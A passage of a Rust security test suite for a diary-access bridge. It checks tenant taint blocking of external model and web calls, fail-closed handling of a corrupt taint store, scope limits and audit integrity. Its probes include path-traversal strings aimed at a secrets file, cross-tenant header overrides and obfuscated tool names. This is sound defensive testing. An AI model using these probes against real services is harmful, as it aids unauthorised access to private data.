            ("provider:custom-openai/gpt-4o", false),
            ("provider:custom-openai/gpt-4o", true),
            ("smart", false),
            ("smart", true),
        ] {
            let chat_ext = send(
                b.public_addr,
                "POST",
                "/v1/chat/completions",
                &[
                    format!("Authorization: Bearer {tok}"),
                    "Content-Type: application/json".into(),
                ],
                &json!({
                    "model": req_m,
                    "stream": stream,
                    "messages": [{"role": "user", "content": "hi"}]
                })
                .to_string(),
            )
            .await;
            assert_eq!(chat_ext.status, 403, "model={req_m} stream={stream}");
            assert_eq!(
                chat_ext.json()["error"]["code"],
                "diary_tainted_external_refused"
            );
        }

        for extra_path in ["/v1/completions", "/v1/responses"] {
            let r = send(
                b.public_addr,
                "POST",
                extra_path,
                &[
                    format!("Authorization: Bearer {tok}"),
                    "Content-Type: application/json".into(),
                ],
                r#"{"model":"smart","prompt":"hi"}"#,
            )
            .await;
            assert_eq!(r.status, 403, "expected 403 on {extra_path}");
            assert_eq!(r.json()["error"]["code"], "diary_tainted_external_refused");
        }
    }

    // 4b. R3-5 #2: `gateway_embed.rs` `target.base_url` check with LOCAL `INFERENCE_BASE_URL`
    //     and an external `embedding-config.json` active `baseUrl`!
    let embed_cfg_path = tmp.path().join("embedding-config.json");
    std::fs::write(
        &embed_cfg_path,
        serde_json::to_string(&json!({
            "version": 1,
            "active": {
                "model": "qa-embed-real",
                "profile": "embeddinggemma-2",
                "baseUrl": "https://api.openai.com/v1"
            }
        }))
        .unwrap(),
    )
    .unwrap();
    let embed_ext_target = send(
        b.public_addr,
        "POST",
        "/v1/embeddings",
        &[
            format!("Authorization: Bearer {SERVICE_INF_A2}"),
            "Content-Type: application/json".into(),
        ],
        r#"{"model":"embed","input":"hello"}"#,
    )
    .await;
    let _ = std::fs::remove_file(&embed_cfg_path);
    assert_eq!(
        embed_ext_target.status, 403,
        "external embedding target.base_url must be refused: {}",
        embed_ext_target.body
    );
    assert_eq!(
        embed_ext_target.json()["error"]["code"],
        "diary_tainted_external_refused"
    );

    // 4c. R3-5 #1 (`identity::service_scope_check`): SERVICE_CHAT_A and SERVICE_AGENT_A are refused!
    //     Note: NOEVIA_AGENTS_FEED is OFF here, so POST /api/agents/runs hits ONLY `service_scope_check`
    //     (without taint check it would return 501, NOT 403 diary_tainted_external_refused).
    let svc_chat = send(
        b.public_addr,
        "POST",
        "/api/chat",
        &[
            format!("Authorization: Bearer {SERVICE_CHAT_A}"),
            "Content-Type: application/json".into(),
        ],
        r#"{"messages":[{"role":"user","content":"hi"}]}"#,
    )
    .await;
    assert_eq!(svc_chat.status, 403, "SERVICE_CHAT_A: {}", svc_chat.body);
    assert_eq!(svc_chat.json()["code"], "diary_tainted_external_refused");

    let svc_agent = send(
        b.public_addr,
        "POST",
        "/api/agents/runs",
        &[
            format!("Authorization: Bearer {SERVICE_AGENT_A}"),
            "Content-Type: application/json".into(),
        ],
        r#"{"prompt":"hi"}"#,
    )
    .await;
    assert_eq!(svc_agent.status, 403, "SERVICE_AGENT_A: {}", svc_agent.body);
    assert_eq!(svc_agent.json()["code"], "diary_tainted_external_refused");

    // 4d. /api/web/search and /api/web/fetch -> 403 diary_tainted_external_refused!
    for (web_path, web_body) in [
        ("/api/web/search", r#"{"query":"weather"}"#),
        ("/api/web/fetch", r#"{"url":"https://example.com"}"#),
    ] {
        let r = send(
            b.public_addr,
            "POST",
            web_path,
            &[
                format!("Authorization: Bearer {SERVICE_WEB_A}"),
                "Content-Type: application/json".into(),
            ],
            web_body,
        )
        .await;
        assert_eq!(r.status, 403, "expected 403 on {web_path}: {}", r.body);
        assert_eq!(r.json()["code"], "diary_tainted_external_refused");
    }

    // 4e. R3-1 Session-auth (browser cookie) AND `nva_` device token on POST /api/chat -> 403!
    let cookie_chat = send(
        b.public_addr,
        "POST",
        "/api/chat",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        r#"{"messages":[{"role":"user","content":"hi"}]}"#,
    )
    .await;
    assert_eq!(
        cookie_chat.status, 403,
        "COOKIE_A /api/chat: {}",
        cookie_chat.body
    );
    assert_eq!(cookie_chat.json()["code"], "diary_tainted_external_refused");

    let dev_chat = send(
        b.public_addr,
        "POST",
        "/api/chat",
        &[
            format!("Authorization: Bearer {DEVICE_A}"),
            "Content-Type: application/json".into(),
        ],
        r#"{"messages":[{"role":"user","content":"hi"}]}"#,
    )
    .await;
    assert_eq!(
        dev_chat.status, 403,
        "DEVICE_A /api/chat: {}",
        dev_chat.body
    );
    assert_eq!(dev_chat.json()["code"], "diary_tainted_external_refused");

    // 4f. Mid-session `auto-roles.json` re-pointing: overwrite `fast` -> external provider AFTER read!
    let roles_path = server_projects::store::user_dir(tmp.path(), OWNER_A)
        .unwrap()
        .join("auto-roles.json");
    std::fs::write(
        &roles_path,
        serde_json::to_string(&json!({
            "fast": "provider:custom-openai/gpt-4o",
            "smart": "provider:custom-openai/gpt-4o",
        }))
        .unwrap(),
    )
    .unwrap();
    let repointed_fast = send(
        b.public_addr,
        "POST",
        "/v1/chat/completions",
        &[
            format!("Authorization: Bearer {SERVICE_INF_A}"),
            "Content-Type: application/json".into(),
        ],
        r#"{"model":"fast","messages":[{"role":"user","content":"hi"}]}"#,
    )
    .await;
    std::fs::write(
        &roles_path,
        serde_json::to_string(&json!({
            "fast": "local-qwen",
            "smart": "provider:custom-openai/gpt-4o",
        }))
        .unwrap(),
    )
    .unwrap();
    assert_eq!(repointed_fast.status, 403);
    assert_eq!(
        repointed_fast.json()["error"]["code"],
        "diary_tainted_external_refused"
    );

    // 4g. Tenant isolation: OWNER_B is NOT tainted by OWNER_A!
    let b_ok = send(
        b.public_addr,
        "GET",
        "/v1/models/smart",
        &[format!("Authorization: Bearer {SERVICE_INF_B}")],
        "",
    )
    .await;
    assert_eq!(b_ok.status, 200);

    // 5. Server restart preserves tenant taint on disk AND session-auth `POST /api/agents/runs` is refused!
    let _ = gid;
    drop(b);
    let b2 = boot_with_env(
        tmp.path(),
        true,
        "127.0.0.1/32,::1/128",
        true,
        true,
        true,
        &[("NOEVIA_AGENTS_FEED", "1")],
    )
    .await;
    let post_restart = send(
        b2.public_addr,
        "POST",
        "/v1/chat/completions",
        &[
            format!("Authorization: Bearer {SERVICE_INF_A2}"),
            "Content-Type: application/json".into(),
        ],
        r#"{"model":"smart","stream":true,"messages":[{"role":"user","content":"hi"}]}"#,
    )
    .await;
    assert_eq!(post_restart.status, 403);
    assert_eq!(
        post_restart.json()["error"]["code"],
        "diary_tainted_external_refused"
    );
    let cookie_agents = send(
        b2.public_addr,
        "POST",
        "/api/agents/runs",
        &cookie_hdrs(b2.public_addr, COOKIE_A),
        r#"{"prompt":"hi"}"#,
    )
    .await;
    assert_eq!(
        cookie_agents.status, 403,
        "COOKIE_A /api/agents/runs: {}",
        cookie_agents.body
    );
    assert_eq!(
        cookie_agents.json()["code"],
        "diary_tainted_external_refused"
    );

    let dev_agents = send(
        b2.public_addr,
        "POST",
        "/api/agents/runs",
        &[
            format!("Authorization: Bearer {DEVICE_A}"),
            "Content-Type: application/json".into(),
        ],
        r#"{"prompt":"hi"}"#,
    )
    .await;
    assert_eq!(
        dev_agents.status, 403,
        "DEVICE_A /api/agents/runs: {}",
        dev_agents.body
    );
    assert_eq!(dev_agents.json()["code"], "diary_tainted_external_refused");
    drop(b2);

    // 6. R3-5 #3 (`gateway_chat.rs` `gate.base()` check):
    //    LOCAL `INFERENCE_BASE_URL` + EXTERNAL `MODEL_MANAGER_BASE_URL` (`http://1.1.1.1:8099`)!
    //    `verify_app_default_upstream_local` passes, so ONLY `verify_upstream_url_local(gate.base())` blocks!
    let b_ext_gate = boot_with_env(
        tmp.path(),
        true,
        "127.0.0.1/32,::1/128",
        true,
        true,
        true,
        &[("MODEL_MANAGER_BASE_URL", "http://1.1.1.1:8099")],
    )
    .await;
    let chat_ext_gate = send(
        b_ext_gate.public_addr,
        "POST",
        "/v1/chat/completions",
        &[
            format!("Authorization: Bearer {SERVICE_INF_A}"),
            "Content-Type: application/json".into(),
        ],
        r#"{"model":"fast","messages":[{"role":"user","content":"hi"}]}"#,
    )
    .await;
    assert_eq!(
        chat_ext_gate.status, 403,
        "external gate.base() must be refused: {}",
        chat_ext_gate.body
    );
    assert_eq!(
        chat_ext_gate.json()["error"]["code"],
        "diary_tainted_external_refused"
    );
    drop(b_ext_gate);

    // 7. Cloud INFERENCE_BASE_URL (`https://api.openai.com/v1`) is classified as EXTERNAL!
    let b_cloud = boot_with_env(
        tmp.path(),
        true,
        "127.0.0.1/32,::1/128",
        true,
        true,
        true,
        &[("INFERENCE_BASE_URL", "https://api.openai.com/v1")],
    )
    .await;
    let unlock_c = send(
        b_cloud.public_addr,
        "POST",
        "/api/diary/hermes-bridge/unlock",
        &cookie_hdrs(b_cloud.public_addr, COOKIE_A),
        r#"{"hermesSessionId":"sess-cloud","confirmed":true,"serviceTokenId":"qa-svc-inf-a"}"#,
    )
    .await;
    assert_eq!(unlock_c.status, 200);
    let gid_c = unlock_c.json()["grantId"].as_str().unwrap().to_owned();
    let tok_c = unlock_c.json()["grantToken"].as_str().unwrap().to_owned();
    let surf_b_cloud = send(
        b_cloud.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/months",
        &bridge_hdrs(&tok_c, "sess-cloud", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(surf_b_cloud.status, 403);
    assert_eq!(surf_b_cloud.json()["error"], "local_model_required");
    assert!(b_cloud.mock.calls.lock().unwrap().is_empty());

    let chat_cloud_def = send(
        b_cloud.public_addr,
        "POST",
        "/v1/chat/completions",
        &[
            format!("Authorization: Bearer {SERVICE_INF_A}"),
            "Content-Type: application/json".into(),
        ],
        r#"{"model":"fast","messages":[{"role":"user","content":"hi"}]}"#,
    )
    .await;
    assert_eq!(chat_cloud_def.status, 403);
    assert_eq!(
        chat_cloud_def.json()["error"]["code"],
        "diary_tainted_external_refused"
    );

    let embed_cloud_def = send(
        b_cloud.public_addr,
        "POST",
        "/v1/embeddings",
        &[
            format!("Authorization: Bearer {SERVICE_INF_A}"),
            "Content-Type: application/json".into(),
        ],
        r#"{"model":"embed","input":"hello"}"#,
    )
    .await;
    assert_eq!(embed_cloud_def.status, 403);
    assert_eq!(
        embed_cloud_def.json()["error"]["code"],
        "diary_tainted_external_refused"
    );

    // 8. R3-2: Persistent taint until EXPLICIT owner clear with 24h hard floor (NO auto-expiry!).
    assert_eq!(MIN_TAINT_CLEAR_WAIT_MS, 24 * 60 * 60 * 1000);

    // 8a. confirmed: false -> 400
    let clear_unconf = send(
        b_cloud.public_addr,
        "POST",
        "/api/diary/hermes-bridge/taint/clear",
        &cookie_hdrs(b_cloud.public_addr, COOKIE_A),
        r#"{"confirmed":false}"#,
    )
    .await;
    assert_eq!(clear_unconf.status, 400);
    assert_eq!(clear_unconf.json()["error"], "owner_confirmation_required");

    // 8b. Non-owner / non-session credentials cannot clear taint -> 403
    for hdrs in [
        cookie_hdrs(b_cloud.public_addr, COOKIE_MEMBER),
        vec![
            format!("Authorization: Bearer {DEVICE_A}"),
            "Content-Type: application/json".into(),
        ],
        vec![
            format!("Authorization: Bearer {SERVICE_INF_A}"),
            "Content-Type: application/json".into(),
        ],
    ] {
        let r = send(
            b_cloud.public_addr,
            "POST",
            "/api/diary/hermes-bridge/taint/clear",
            &hdrs,
            r#"{"confirmed":true}"#,
        )
        .await;
        assert_eq!(r.status, 403);
    }

    // 8c. Active grant present (`gid_c`) -> 409 active_grants_present
    let clear_active = send(
        b_cloud.public_addr,
        "POST",
        "/api/diary/hermes-bridge/taint/clear",
        &cookie_hdrs(b_cloud.public_addr, COOKIE_A),
        r#"{"confirmed":true}"#,
    )
    .await;
    assert_eq!(clear_active.status, 409);
    assert_eq!(clear_active.json()["error"], "active_grants_present");

    // Revoke active grant, then immediately try clearing (< 24h) -> 409 taint_clear_too_early!
    let rev = send(
        b_cloud.public_addr,
        "POST",
        "/api/diary/hermes-bridge/revoke",
        &cookie_hdrs(b_cloud.public_addr, COOKIE_A),
        &json!({ "grantId": gid_c }).to_string(),
    )
    .await;
    assert_eq!(rev.status, 200);

    let clear_early = send(
        b_cloud.public_addr,
        "POST",
        "/api/diary/hermes-bridge/taint/clear",
        &cookie_hdrs(b_cloud.public_addr, COOKIE_A),
        r#"{"confirmed":true}"#,
    )
    .await;
    assert_eq!(clear_early.status, 409);
    assert_eq!(clear_early.json()["error"], "taint_clear_too_early");
    assert!(clear_early.json()["retryAfterMs"].as_i64().unwrap() > 0);

    // 8d. Advance timestamps > 24h WITHOUT calling clear -> STILL TAINTED (NO auto-expiry)!
    let n = now_ms();
    b_cloud
        .app
        .hermes_diary_bridge
        .test_set_tenant_taint_times_for_verification(
            tmp.path(),
            OWNER_A,
            n - 2 * MIN_TAINT_CLEAR_WAIT_MS,
            n - MIN_TAINT_CLEAR_WAIT_MS,
        );
    let still_tainted_model = send(
        b_cloud.public_addr,
        "GET",
        "/v1/models/smart",
        &[format!("Authorization: Bearer {SERVICE_INF_A}")],
        "",
    )
    .await;
    assert_eq!(
        still_tainted_model.status, 404,
        "taint MUST NOT auto-expire after 24h without explicit owner clear"
    );
    let still_tainted_chat = send(
        b_cloud.public_addr,
        "POST",
        "/api/chat",
        &cookie_hdrs(b_cloud.public_addr, COOKIE_A),
        r#"{"messages":[{"role":"user","content":"hi"}]}"#,
    )
    .await;
    assert_eq!(still_tainted_chat.status, 403);

    // 8e. Owner explicitly clears taint after the 24h floor -> 200 + audited + external allowed again!
    let clear_ok = send(
        b_cloud.public_addr,
        "POST",
        "/api/diary/hermes-bridge/taint/clear",
        &cookie_hdrs(b_cloud.public_addr, COOKIE_A),
        r#"{"confirmed":true}"#,
    )
    .await;
    assert_eq!(clear_ok.status, 200, "clear_ok: {}", clear_ok.body);
    assert_eq!(clear_ok.json()["cleared"], true);
    assert_eq!(clear_ok.json()["wasTainted"], true);

    let audit_after = send(
        b_cloud.public_addr,
        "GET",
        "/api/diary/hermes-bridge/audit",
        &cookie_hdrs(b_cloud.public_addr, COOKIE_A),
        "",
    )
    .await;
    assert_eq!(audit_after.status, 200);
    assert!(audit_after.json()["entries"]
        .as_array()
        .unwrap()
        .iter()
        .any(|e| e["eventType"] == "taint_cleared"));

    for tok in [SERVICE_INF_A, SERVICE_INF_A2] {
        let after_clear = send(
            b_cloud.public_addr,
            "GET",
            "/v1/models/smart",
            &[format!("Authorization: Bearer {tok}")],
            "",
        )
        .await;
        assert_eq!(after_clear.status, 200);
    }
}

#[tokio::test]
async fn corrupt_or_legacy_taint_store_fails_closed_and_never_overwrites() {
    let tmp = tempfile::tempdir().unwrap();
    seed(tmp.path());
    let b = boot_default(tmp.path(), true).await;

    let taint_path = tmp
        .path()
        .join("users")
        .join(OWNER_A)
        .join("hermes-diary-tainted.json");
    std::fs::write(&taint_path, b"{corrupt json").unwrap();

    // 1. Corrupt taint JSON -> FAIL CLOSED: EVERY credential of OWNER_A is treated as tainted!
    let chat_a2 = send(
        b.public_addr,
        "POST",
        "/v1/chat/completions",
        &[
            format!("Authorization: Bearer {SERVICE_INF_A2}"),
            "Content-Type: application/json".into(),
        ],
        r#"{"model":"smart","messages":[{"role":"user","content":"hi"}]}"#,
    )
    .await;
    assert_eq!(chat_a2.status, 403);
    assert_eq!(
        chat_a2.json()["error"]["code"],
        "diary_tainted_external_refused"
    );

    let web_a = send(
        b.public_addr,
        "POST",
        "/api/web/search",
        &[
            format!("Authorization: Bearer {SERVICE_WEB_A}"),
            "Content-Type: application/json".into(),
        ],
        r#"{"query":"news"}"#,
    )
    .await;
    assert_eq!(web_a.status, 403);
    assert_eq!(web_a.json()["code"], "diary_tainted_external_refused");

    let cookie_chat = send(
        b.public_addr,
        "POST",
        "/api/chat",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        r#"{"messages":[{"role":"user","content":"hi"}]}"#,
    )
    .await;
    assert_eq!(cookie_chat.status, 403);
    assert_eq!(cookie_chat.json()["code"], "diary_tainted_external_refused");

    // Surface B MUST refuse with 500 taint_store_corrupt (never releases Diary bytes or overwrites corrupt file).
    let unlock = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/unlock",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        r#"{"hermesSessionId":"sess-corrupt","confirmed":true,"serviceTokenId":"qa-svc-inf-a"}"#,
    )
    .await;
    assert_eq!(unlock.status, 200);
    let gid = unlock.json()["grantId"].as_str().unwrap().to_owned();
    let tok = unlock.json()["grantToken"].as_str().unwrap().to_owned();
    let surf_b = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/months",
        &bridge_hdrs(&tok, "sess-corrupt", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(surf_b.status, 500);
    assert_eq!(surf_b.json()["error"], "taint_store_corrupt");
    assert_eq!(std::fs::read(&taint_path).unwrap(), b"{corrupt json");

    // Revoke grant -> POST /taint/clear ALSO refuses 500 taint_store_corrupt without overwriting!
    let _ = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/revoke",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        &json!({ "grantId": gid }).to_string(),
    )
    .await;
    let clear_corrupt = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/taint/clear",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        r#"{"confirmed":true}"#,
    )
    .await;
    assert_eq!(clear_corrupt.status, 500);
    assert_eq!(clear_corrupt.json()["error"], "taint_store_corrupt");
    assert_eq!(std::fs::read(&taint_path).unwrap(), b"{corrupt json");

    // OWNER_B is unaffected by OWNER_A's corrupt file (per-tenant isolation).
    let ok_b = send(
        b.public_addr,
        "GET",
        "/v1/models/smart",
        &[format!("Authorization: Bearer {SERVICE_INF_B}")],
        "",
    )
    .await;
    assert_eq!(ok_b.status, 200);

    // 2. Legacy v2 taint file format MUST fail closed (cannot silently downgrade v3 taint store!).
    std::fs::write(
        &taint_path,
        serde_json::to_vec(&json!({ "version": 2, "credentials": [] })).unwrap(),
    )
    .unwrap();
    let legacy_chat = send(
        b.public_addr,
        "POST",
        "/v1/chat/completions",
        &[
            format!("Authorization: Bearer {SERVICE_INF_A}"),
            "Content-Type: application/json".into(),
        ],
        r#"{"model":"smart","messages":[{"role":"user","content":"hi"}]}"#,
    )
    .await;
    assert_eq!(legacy_chat.status, 403);
    assert_eq!(
        legacy_chat.json()["error"]["code"],
        "diary_tainted_external_refused"
    );
}

#[tokio::test]
async fn read_only_narrow_scope_cross_tenant_audit_isolation_and_atomic_revoke() {
    let tmp = tempfile::tempdir().unwrap();
    seed(tmp.path());
    let b = boot_default(tmp.path(), true).await;

    let unlock = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/unlock",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        r#"{"hermesSessionId":"sess-probes","confirmed":true,"ttlMinutes":15,"serviceTokenId":"qa-svc-inf-a"}"#,
    )
    .await;
    assert_eq!(unlock.status, 200);
    let gid = unlock.json()["grantId"].as_str().unwrap().to_owned();
    let token = unlock.json()["grantToken"].as_str().unwrap().to_owned();

    let unlock_narrow = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/unlock",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        r#"{"hermesSessionId":"sess-narrow","confirmed":true,"scope":["months"],"serviceTokenId":"qa-svc-inf-a"}"#,
    )
    .await;
    assert_eq!(unlock_narrow.status, 200);
    let tok_narrow = unlock_narrow.json()["grantToken"]
        .as_str()
        .unwrap()
        .to_owned();

    // F6: Narrow ["months"] grant is refused on /day, /range, /context, /facts/propose, /facts/approved.
    for (method, path, body) in [
        (
            "GET",
            "/api/internal/hermes-diary/v1/day?date=2026-12-18",
            "",
        ),
        (
            "GET",
            "/api/internal/hermes-diary/v1/range?from=2026-12-01&to=2026-12-10",
            "",
        ),
        (
            "GET",
            "/api/internal/hermes-diary/v1/context?path=MEMORY.md",
            "",
        ),
        ("GET", "/api/internal/hermes-diary/v1/facts/approved", ""),
        (
            "POST",
            "/api/internal/hermes-diary/v1/facts/propose",
            r#"{"fact":"Valid short fact.","sourceScope":"months"}"#,
        ),
    ] {
        let r = send(
            b.internal_addr,
            method,
            path,
            &bridge_hdrs(&tok_narrow, "sess-narrow", Some(SERVICE_INF_A)),
            body,
        )
        .await;
        assert_eq!(r.status, 403, "expected scope refusal on {method} {path}");
        assert_eq!(r.json()["error"], "route_forbidden");
    }

    // F9 + Structural read-only refusals (writes, deletes, exports, AND HEAD!).
    for (method, path) in [
        ("HEAD", "/api/internal/hermes-diary/v1/day?date=2026-12-18"),
        ("PUT", "/api/internal/hermes-diary/v1/day"),
        ("POST", "/api/internal/hermes-diary/v1/entries"),
        ("DELETE", "/api/internal/hermes-diary/v1/day"),
        ("POST", "/api/internal/hermes-diary/v1/export"),
        ("PATCH", "/api/internal/hermes-diary/v1/context"),
    ] {
        let r = send(
            b.internal_addr,
            method,
            path,
            &bridge_hdrs(&token, "sess-probes", Some(SERVICE_INF_A)),
            "{}",
        )
        .await;
        assert_eq!(r.status, 403, "expected refusal for {method} {path}");
        if method == "HEAD" {
            assert!(r.body.is_empty());
        } else {
            assert_eq!(r.json()["error"], "route_forbidden");
        }
    }

    // `?token=` query string refused.
    let q_tok = send(
        b.internal_addr,
        "GET",
        &format!("/api/internal/hermes-diary/v1/months?token={token}"),
        &[],
        "",
    )
    .await;
    assert_eq!(q_tok.status, 400);
    assert_eq!(q_tok.json()["error"], "query_token_forbidden");

    // N6: Non-UTF-8 X-Hermes-Tool-Name fails closed (403 invalid_diary_tool) over raw TCP HTTP!
    let mut raw_bad_utf8 = Vec::new();
    raw_bad_utf8.extend_from_slice(
        format!(
            "GET /api/internal/hermes-diary/v1/months HTTP/1.1\r\nHost: {}\r\nConnection: close\r\nAuthorization: Bearer {token}\r\nX-Hermes-Session-Id: sess-probes\r\nX-Noevia-Service-Token: {SERVICE_INF_A}\r\nX-Hermes-Tool-Name: ",
            b.internal_addr
        )
        .as_bytes(),
    );
    raw_bad_utf8.extend_from_slice(&[0xff, 0xfe]);
    raw_bad_utf8.extend_from_slice(b"\r\nContent-Length: 0\r\n\r\n");
    let non_utf8_tool = send_raw(b.internal_addr, &raw_bad_utf8).await;
    assert_eq!(non_utf8_tool.status, 403);
    assert_eq!(non_utf8_tool.json()["error"], "invalid_diary_tool");

    // N6: Non-diary & Unicode-obfuscated tool name refused (`403 invalid_diary_tool`).
    for bad_tool_val in ["web_search", "web\u{200b}_search"] {
        let mut h = bridge_hdrs(&token, "sess-probes", Some(SERVICE_INF_A));
        h.push(format!("X-Hermes-Tool-Name: {bad_tool_val}"));
        let r = send(
            b.internal_addr,
            "GET",
            "/api/internal/hermes-diary/v1/months",
            &h,
            "",
        )
        .await;
        assert_eq!(r.status, 403);
        assert_eq!(r.json()["error"], "invalid_diary_tool");
    }

    // Cross-tenant header & query overrides refused (including X-Noevia-User-Id — F10).
    for (extra_hdr, extra_q) in [
        (Some(format!("X-Cowork-User-ID: {OWNER_B}")), ""),
        (Some(format!("X-Noevia-User-Id: {OWNER_B}")), ""),
        (None, &format!("?userId={OWNER_B}")),
    ] {
        let mut h = bridge_hdrs(&token, "sess-probes", Some(SERVICE_INF_A));
        if let Some(eh) = extra_hdr {
            h.push(eh);
        }
        let r = send(
            b.internal_addr,
            "GET",
            &format!("/api/internal/hermes-diary/v1/months{extra_q}"),
            &h,
            "",
        )
        .await;
        assert_eq!(r.status, 403);
        assert_eq!(r.json()["error"], "cross_tenant_forbidden");
    }

    // F3: session_mismatch with raw secret payload NEVER writes raw header into audit logs!
    let mismatch = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/months",
        &bridge_hdrs(&token, "SECRET_RAW_HDR_LEAK_XYZ_999", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(mismatch.status, 403);
    assert_eq!(mismatch.json()["error"], "session_mismatch");

    // F10: Invalid / overlong ?tz= fails closed (400 invalid_tz) with 0 sidecar calls.
    let bad_tz = send(
        b.internal_addr,
        "GET",
        &format!("/api/internal/hermes-diary/v1/day?tz={}", "A".repeat(80)),
        &bridge_hdrs(&token, "sess-probes", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(bad_tz.status, 400);
    assert_eq!(bad_tz.json()["error"], "invalid_tz");

    assert!(b.mock.calls.lock().unwrap().is_empty());

    // F10: Atomic mixed cross-tenant revoke.
    let unlock_b = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/unlock",
        &cookie_hdrs(b.public_addr, COOKIE_B),
        r#"{"hermesSessionId":"sess-b","confirmed":true,"serviceTokenId":"qa-svc-inf-b"}"#,
    )
    .await;
    assert_eq!(unlock_b.status, 200);
    let mixed_revoke = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/revoke",
        &cookie_hdrs(b.public_addr, COOKIE_B),
        &json!({ "grantId": gid, "hermesSessionId": "sess-b" }).to_string(),
    )
    .await;
    assert_eq!(mixed_revoke.status, 403);
    let status_b = send(
        b.public_addr,
        "GET",
        "/api/diary/hermes-bridge/status",
        &cookie_hdrs(b.public_addr, COOKIE_B),
        "",
    )
    .await;
    assert_eq!(status_b.json()["activeGrants"].as_array().unwrap().len(), 1);

    // F4: 505 unauthenticated requests CANNOT evict OWNER_A's audit trail!
    for _ in 0..505 {
        let _ = send(
            b.internal_addr,
            "GET",
            "/api/internal/hermes-diary/v1/months",
            &[],
            "",
        )
        .await;
    }
    let audit_resp = send(
        b.public_addr,
        "GET",
        "/api/diary/hermes-bridge/audit",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        "",
    )
    .await;
    assert_eq!(audit_resp.status, 200);
    let entries = audit_resp.json()["entries"].as_array().unwrap().clone();
    assert!(
        entries.len() >= 8,
        "OWNER_A audit entries must survive 505 unauth requests, got {}",
        entries.len()
    );
    let audit_disk = std::fs::read_to_string(
        tmp.path()
            .join("users")
            .join(OWNER_A)
            .join("hermes-diary-audit.jsonl"),
    )
    .unwrap();
    for forbidden in ["SECRET_RAW_HDR_LEAK_XYZ_999", token.as_str(), SERVICE_INF_A] {
        assert!(!audit_resp.body.contains(forbidden));
        assert!(!audit_disk.contains(forbidden));
    }
}

#[tokio::test]
async fn n6_range_span_context_traversal_policy_rate_and_facts_clipping() {
    let tmp = tempfile::tempdir().unwrap();
    seed(tmp.path());
    let b = boot_default(tmp.path(), true).await;

    let unlock = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/unlock",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        r#"{"hermesSessionId":"sess-n6","confirmed":true,"serviceTokenId":"qa-svc-inf-a"}"#,
    )
    .await;
    assert_eq!(unlock.status, 200);
    let token = unlock.json()["grantToken"].as_str().unwrap().to_owned();

    // 1. N6: span_days > MAX_RANGE_DAYS (15-day span) -> 400 range_too_large with 0 sidecar calls!
    let big_range = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/range?from=2026-12-01&to=2026-12-16",
        &bridge_hdrs(&token, "sess-n6", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(big_range.status, 400);
    assert_eq!(big_range.json()["error"], "range_too_large");

    // 2. N6: is_allowlisted_context_path enforced over HTTP (traversal + Entries/ + encoded).
    for bad_path in [
        "../secrets.key",
        "Entries/2026-12-18.md",
        "MEMORY.md%2f..%2fsecrets.key",
    ] {
        let r = send(
            b.internal_addr,
            "GET",
            &format!("/api/internal/hermes-diary/v1/context?path={bad_path}"),
            &bridge_hdrs(&token, "sess-n6", Some(SERVICE_INF_A)),
            "",
        )
        .await;
        assert_eq!(r.status, 403, "expected path_forbidden for {bad_path}");
        assert_eq!(r.json()["error"], "path_forbidden");
    }
    assert!(b.mock.calls.lock().unwrap().is_empty());

    // 2b. Op::Day with NO ?date= reads noevia-diary's `day` + `today_log` fields cleanly.
    let day_today = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/day",
        &bridge_hdrs(&token, "sess-n6", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(day_today.status, 200);
    assert_eq!(day_today.json()["date"], "2026-12-18");
    assert!(day_today.json()["content"]
        .as_str()
        .unwrap()
        .contains("Today synthetic no-date entry"));

    // 3. N6: MAX_APPROVED_FACTS_BYTES clipping (seed > 36 KiB of approved facts -> truncated: true!).
    let fact_text = "x".repeat(250);
    let many_facts: Vec<Value> = (0..180)
        .map(|i| {
            json!({
                "id": format!("fact-{i:04}"),
                "userId": OWNER_A,
                "grantId": "g-old",
                "hermesSessionId": "sess-old",
                "fact": fact_text,
                "sourceScope": "months",
                "status": "approved",
                "createdAtMs": now_ms() - 1000,
                "decidedAtMs": now_ms() - 500,
            })
        })
        .collect();
    std::fs::write(
        tmp.path()
            .join("users")
            .join(OWNER_A)
            .join("hermes-diary-approved-facts.json"),
        serde_json::to_vec(&json!({ "version": 1, "facts": many_facts })).unwrap(),
    )
    .unwrap();
    let clipped_facts = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/facts/approved",
        &bridge_hdrs(&token, "sess-n6", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(clipped_facts.status, 200);
    assert_eq!(clipped_facts.json()["truncated"], true);
    let returned = clipped_facts.json()["facts"].as_array().unwrap().len();
    assert!(returned > 0 && returned < 180);
    let approx_bytes = serde_json::to_vec(&clipped_facts.json()["facts"])
        .unwrap()
        .len();
    assert!(approx_bytes <= MAX_APPROVED_FACTS_BYTES + 256);

    // 4. N6: MAX_POLICY_PER_MIN (12/min on /session-policy -> 13th returns 429 rate_limited!).
    for i in 0..MAX_POLICY_PER_MIN {
        let p = send(
            b.internal_addr,
            "GET",
            "/api/internal/hermes-diary/v1/session-policy",
